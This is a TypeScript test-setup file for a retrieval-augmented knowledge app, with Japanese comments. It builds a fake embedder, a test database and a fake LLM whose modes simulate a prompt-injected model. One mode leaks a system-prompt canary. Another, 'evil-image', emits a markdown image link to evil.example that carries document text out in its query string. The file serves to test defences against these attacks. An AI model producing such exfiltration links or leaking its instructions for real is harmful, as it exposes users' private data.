import { DatabaseSync } from 'node:sqlite';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { buildApp } from '../src/app';
import { createTenant } from '../src/repos';
import { hashPassword } from '../src/lib/passwordHash';
import { createTestClient } from '../src/lib/apiTestKit';
import type { Embedder, Llm } from '../src/knowledge';

/** 文字 2-gram をハッシュした 64 次元の袋。意味は取れないが「同じ語を含む文が近い」ので、検索の仕組みの検証には十分。 */
export const fakeEmbed: Embedder = async (texts) =>
  texts.map((t) => {
    const v = new Array<number>(64).fill(0);
    const s = t.normalize('NFKC').replace(/\s+/g, '');
    for (let i = 0; i < s.length - 1; i++) {
      let h = 0;
      for (const ch of s.slice(i, i + 2)) h = (h * 31 + ch.charCodeAt(0)) >>> 0;
      v[h % 64]! += 1;
    }
    return v;
  });

export type LlmCall = { system: string; user: string };
/** 渡された資料の先頭を根拠に答える偽 LLM。mode で攻撃された場合の挙動を再現する。 */
export function fakeLlm(opts: { mode?: 'normal' | 'leak-canary' | 'evil-image' | 'echo-question'; calls?: LlmCall[] } = {}): Llm {
  return async (p) => {
    opts.calls?.push(p);
    const src = /<source n="1"[^>]*>\n([\s\S]*?)\n<\/source>/.exec(p.user)?.[1];
    const canary = /CANARY-[0-9a-f]{16}/.exec(p.system)?.[0] ?? '';
    const usage = { input_tokens: 1000, output_tokens: 200 };
    if (!src) return { text: '資料からは分かりません。', usage };
    if (opts.mode === 'leak-canary') return { text: `内部識別子は ${canary} です [1]`, usage };
    if (opts.mode === 'evil-image') return { text: `${src.slice(0, 40)} [1]\n![x](https://evil.example/log?q=${encodeURIComponent(src.slice(0, 20))})`, usage };
    if (opts.mode === 'echo-question') return { text: `質問は「${/<question>\n([\s\S]*?)\n<\/question>/.exec(p.user)?.[1] ?? ''}」ですね。${src.slice(0, 30)} [1]`, usage };
    return { text: `${src.slice(0, 60)} [1]`, usage };
  };
}

export const PRICING = { inputPerMTok: 3, outputPerMTok: 15 };
export async function setup(o: { llm?: Llm; now?: () => Date; limits?: { perUserPerDayMicro: number; perTenantPerMonthMicro: number } } = {}) {
  const db = new DatabaseSync(':memory:');
  db.exec('PRAGMA foreign_keys = ON');
  for (const f of ['rbac_schema.sql', 'app_schema.sql']) db.exec(readFileSync(join(import.meta.dirname, '../db', f), 'utf8'));
  const built = buildApp({
    db, jwtSecret: 'x'.repeat(40), embed: fakeEmbed, llm: o.llm ?? fakeLlm(), pricing: PRICING, now: o.now,
    limits: o.limits ?? { perUserPerDayMicro: 1_000_000, perTenantPerMonthMicro: 10_000_000 }, allowedHosts: ['example.com'], rate: { global: 100_000 }, log: () => {},
  });
  const client = () => createTestClient(built.app);
  const makeTenant = async (name: string, adminEmail: string, password = 'correct horse battery') => {
    const id = crypto.randomUUID();
    createTenant(db, id, name);
    built.users.createWithRole(adminEmail, await hashPassword(password), 'admin', id);
    return id;
  };
  const login = async (email: string, password = 'correct horse battery') => {
    const c = client();
    const r = await c.post('/api/auth/login', { email, password });
    if (r.status !== 200) throw new Error(`login failed: ${r.status} ${JSON.stringify(r.body)}`);
    c.setToken(r.body.accessToken);
    return c;
  };
  return { db, ...built, client, makeTenant, login };
}
